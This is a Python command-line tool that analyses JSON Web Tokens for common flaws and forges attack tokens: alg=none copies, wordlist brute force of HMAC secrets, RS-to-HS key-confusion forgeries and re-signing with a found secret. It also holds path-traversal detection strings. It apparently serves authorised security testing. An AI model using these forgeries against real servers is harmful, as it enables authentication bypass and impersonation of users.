#!/usr/bin/env python3
# jwt-analyzer - pull a JSON Web Token apart and look for the usual ways it
# breaks: alg=none, weak HMAC secrets, RS->HS key confusion, dodgy kid/jku
# headers, missing expiry. Also forges tokens so you can actually test the
# server instead of just reading a report.
#
# The signing/brute paths are plain hmac + hashlib, so the core runs on a
# stock Python with nothing installed. RSA/EC *verification* needs the
# `cryptography` package; if it isn't there those few checks just say so.

import argparse
import base64
import binascii
import hashlib
import hmac
import json
import sys
import time

try:
    from cryptography.hazmat.primitives import hashes, serialization
    from cryptography.hazmat.primitives.asymmetric import padding, ec
    from cryptography.exceptions import InvalidSignature
    _HAVE_CRYPTO = True
except Exception:
    _HAVE_CRYPTO = False

HMAC_HASHES = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}

# how worried to be, low number sorts first on output
LEVELS = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}


def _color(txt, code):
    return txt if not sys.stdout.isatty() else "\033[%sm%s\033[0m" % (code, txt)


def paint(level, txt):
    return _color(txt, {"critical": "1;31", "high": "1;31", "medium": "1;33",
                        "low": "1;34", "info": "0;90"}.get(level, "0"))


# --- base64url ----------------------------------------------------------------
def b64url_dec(seg):
    if isinstance(seg, str):
        seg = seg.encode()
    seg += b"=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg)


def b64url_enc(raw):
    if isinstance(raw, str):
        raw = raw.encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def split_token(tok):
    tok = tok.strip()
    parts = tok.split(".")
    if len(parts) != 3:
        raise ValueError("expected 3 dot-separated parts, got %d" % len(parts))
    return parts


def decode(tok):
    h, p, sig = split_token(tok)
    header = json.loads(b64url_dec(h))
    try:
        payload = json.loads(b64url_dec(p))
    except (ValueError, binascii.Error):
        # not every JWT carries JSON in the body (rare, but don't crash on it)
        payload = {"<raw>": b64url_dec(p).decode("utf-8", "replace")}
    return header, payload, sig


# --- signing ------------------------------------------------------------------
def sign_hmac(alg, secret, signing_input):
    if isinstance(secret, str):
        secret = secret.encode()
    mac = hmac.new(secret, signing_input.encode(), HMAC_HASHES[alg]).digest()
    return b64url_enc(mac)


def make_token(header, payload, secret=None):
    h = b64url_enc(json.dumps(header, separators=(",", ":")))
    p = b64url_enc(json.dumps(payload, separators=(",", ":")))
    signing_input = h + "." + p
    alg = header.get("alg", "none")
    if alg == "none" or alg is None:
        return signing_input + "."
    if alg in HMAC_HASHES:
        return signing_input + "." + sign_hmac(alg, secret or "", signing_input)
    raise ValueError("make_token only signs HS*/none, not %r" % alg)


# --- individual checks --------------------------------------------------------
def check_alg_none(header, found):
    alg = str(header.get("alg", "")).lower()
    if alg in ("none", ""):
        found.append(("critical", "alg=none",
                      "Header declares an unsigned token. If the backend honours it "
                      "you can rewrite any claim. Try the --forge-none output."))


def check_weak_alg(header, found):
    alg = header.get("alg")
    if alg == "HS256" and header.get("typ") not in (None, "JWT", "at+jwt"):
        return
    if isinstance(alg, str) and alg.startswith("HS"):
        found.append(("info", "symmetric signature",
                      "HS* means one shared secret signs and verifies. Worth a brute "
                      "(-w) and, if an RSA public key is exposed, an RS->HS confusion test."))


def check_kid(header, found):
    kid = header.get("kid")
    if kid is None:
        return
    s = str(kid)
    if any(t in s for t in ("../", "..\\", "/etc/", "file:", "\x00")):
        found.append(("high", "kid path traversal",
                      "kid=%r looks like a file path. Servers that read a key file named "
                      "by kid can be pointed at /dev/null or a predictable file." % s))
    if any(c in s for c in "'\";=") or " or " in s.lower():
        found.append(("high", "kid injection",
                      "kid=%r contains SQL/command-ish characters - test the lookup for "
                      "injection (a kid resolving to an attacker-known value forges the token)." % s))


def check_external_key(header, found):
    for field, note in (("jku", "JWK Set URL"), ("x5u", "X.509 URL")):
        if field in header:
            found.append(("high", "%s header present" % field,
                          "%s=%r. The verifier fetches a key from this URL; if the host "
                          "isn't allow-listed it's SSRF and, worse, key injection - host "
                          "your own JWKS and resign." % (field, header[field])))
    if "jwk" in header:
        found.append(("high", "embedded jwk",
                      "Token ships its own public key in the header. Naive libraries verify "
                      "against it, so you sign with your own key and set jwk to match."))


def check_claims(payload, found):
    now = int(time.time())
    exp = payload.get("exp")
    if exp is None:
        found.append(("medium", "no exp claim",
                      "Token never expires on its own - a leaked one is good forever."))
    elif isinstance(exp, (int, float)) and exp < now:
        found.append(("info", "expired", "exp was %d, %d seconds ago."
                      % (int(exp), now - int(exp))))
    if "nbf" in payload and isinstance(payload["nbf"], (int, float)) and payload["nbf"] > now:
        found.append(("info", "not yet valid", "nbf is in the future."))
    if payload.get("iat") and isinstance(payload["iat"], (int, float)) and payload["iat"] > now + 60:
        found.append(("low", "iat in the future", "Clock skew or a hand-made token."))


# --- the heavier checks -------------------------------------------------------
def brute_secret(tok, words):
    header, _, sig = decode(tok)
    alg = header.get("alg")
    if alg not in HMAC_HASHES:
        return None
    h, p, _ = split_token(tok)
    signing_input = h + "." + p
    for w in words:
        w = w.rstrip("\n")
        if sign_hmac(alg, w, signing_input) == sig:
            return w
    return None


def rs_to_hs_confusion(tok, public_key_pem):
    """Build the HS256 forgery for a public-key-signed token: sign it with the
    server's PUBLIC key as the HMAC secret. Libraries that pick the verify
    routine from the token's own alg will accept it.

    You can't prove the server is vulnerable from the token alone, so this
    returns (forged_token, key_matches). key_matches is True when the public
    key actually verifies the original RS/ES signature (so it's definitely the
    right key), False if it doesn't, None if we couldn't check."""
    header, payload, _ = decode(tok)
    if not str(header.get("alg", "")).upper().startswith(("RS", "ES", "PS")):
        return None
    forged = make_token(dict(header, alg="HS256"), payload, secret=public_key_pem)
    key_matches = verify(tok, public_key_pem=public_key_pem)  # None without cryptography
    return forged, key_matches


def verify(tok, secret=None, public_key_pem=None):
    header, _, sig = decode(tok)
    alg = header.get("alg")
    h, p, _ = split_token(tok)
    signing_input = h + "." + p
    if alg in HMAC_HASHES:
        if secret is None:
            return None
        return hmac.compare_digest(sign_hmac(alg, secret, signing_input), sig)
    if alg and alg[:2] in ("RS", "ES", "PS"):
        if not (_HAVE_CRYPTO and public_key_pem):
            return None
        try:
            key = serialization.load_pem_public_key(
                public_key_pem.encode() if isinstance(public_key_pem, str) else public_key_pem)
        except (ValueError, TypeError):
            return None  # not a usable PEM public key - can't say either way
        raw_sig = b64url_dec(sig)
        try:
            if alg.startswith("RS"):
                key.verify(raw_sig, signing_input.encode(),
                           padding.PKCS1v15(), getattr(hashes, "SHA" + alg[2:])())
            elif alg.startswith("PS"):
                key.verify(raw_sig, signing_input.encode(),
                           padding.PSS(mgf=padding.MGF1(getattr(hashes, "SHA" + alg[2:])()),
                                       salt_length=padding.PSS.MAX_LENGTH),
                           getattr(hashes, "SHA" + alg[2:])())
            else:  # ES
                key.verify(raw_sig, signing_input.encode(),
                           ec.ECDSA(getattr(hashes, "SHA" + alg[2:])()))
            return True
        except (InvalidSignature, ValueError):
            return False
    return None


# --- analysis driver ----------------------------------------------------------
def analyze(tok, words=None, public_key_pem=None):
    header, payload, _ = decode(tok)
    found = []
    check_alg_none(header, found)
    check_weak_alg(header, found)
    check_kid(header, found)
    check_external_key(header, found)
    check_claims(payload, found)

    if words:
        hit = brute_secret(tok, words)
        if hit is not None:
            found.append(("critical", "weak HMAC secret",
                          "Signature verifies with the secret %r - resign anything you like." % hit))
    if public_key_pem:
        res = rs_to_hs_confusion(tok, public_key_pem)
        if res:
            forged, key_matches = res
            if key_matches is True:
                found.append(("critical", "RS->HS algorithm confusion",
                              "The supplied public key verifies the original signature, so "
                              "it's the real key. Send this HS256 forgery - if it's accepted "
                              "the server confuses the alg families:\n    " + forged))
            else:
                hint = ("couldn't confirm the key matches (install cryptography to check)"
                        if key_matches is None else
                        "note: this key does NOT verify the original signature")
                found.append(("high", "RS->HS algorithm confusion (candidate)",
                              "Try this HS256 forgery against the server (%s):\n    %s"
                              % (hint, forged)))

    found.sort(key=lambda f: LEVELS.get(f[0], 9))
    return header, payload, found


# --- output -------------------------------------------------------------------
def human_time(v):
    try:
        return time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime(int(v)))
    except Exception:
        return str(v)


def print_report(header, payload, found):
    print("header")
    print("  " + json.dumps(header, indent=2).replace("\n", "\n  "))
    print("payload")
    pretty = dict(payload)
    for k in ("exp", "iat", "nbf", "auth_time"):
        if k in pretty and isinstance(pretty[k], (int, float)):
            pretty[k] = "%s  (%s)" % (pretty[k], human_time(pretty[k]))
    print("  " + json.dumps(pretty, indent=2, default=str).replace("\n", "\n  "))
    print()
    if not found:
        print("no obvious issues - still confirm the alg the server actually accepts")
        return
    for level, name, note in found:
        tag = paint(level, "[%s]" % level.upper())
        print("%s %s" % (tag, name))
        for line in note.splitlines():
            print("      " + line)


def load_words(path):
    with open(path, encoding="utf-8", errors="ignore") as fh:
        return [ln.rstrip("\n") for ln in fh if ln.strip() and not ln.startswith("#")]


def main(argv=None):
    ap = argparse.ArgumentParser(
        description="Inspect and attack JSON Web Tokens.",
        epilog="Only test tokens you are allowed to.")
    ap.add_argument("token", nargs="?", help="the JWT (or read one from stdin)")
    ap.add_argument("-w", "--wordlist", help="secrets to try against HS* tokens")
    ap.add_argument("-p", "--public-key", help="server RSA/EC public key (PEM) for the "
                                                "RS->HS confusion test")
    ap.add_argument("--forge-none", action="store_true",
                    help="print an alg=none copy of the token")
    ap.add_argument("--forge-secret", metavar="SECRET",
                    help="re-sign the token (HS256) with this secret and print it")
    ap.add_argument("--json", action="store_true", help="machine-readable output")
    args = ap.parse_args(argv)

    tok = args.token or sys.stdin.read().strip()
    if not tok:
        ap.error("no token given")

    pub = None
    if args.public_key:
        with open(args.public_key, encoding="utf-8") as fh:
            pub = fh.read()
    words = load_words(args.wordlist) if args.wordlist else None

    try:
        header, payload, found = analyze(tok, words=words, public_key_pem=pub)
    except (ValueError, binascii.Error, json.JSONDecodeError) as e:
        sys.exit("could not parse token: %s" % e)

    if args.forge_none:
        print(make_token(dict(header, alg="none"), payload))
        return 0
    if args.forge_secret:
        print(make_token(dict(header, alg="HS256"), payload, secret=args.forge_secret))
        return 0

    if args.json:
        print(json.dumps({"header": header, "payload": payload,
                          "findings": [{"level": l, "issue": n, "note": d}
                                       for l, n, d in found]}, indent=2, default=str))
    else:
        print_report(header, payload, found)

    return 2 if any(l in ("critical", "high") for l, _, _ in found) else 0


if __name__ == "__main__":
    sys.exit(main())
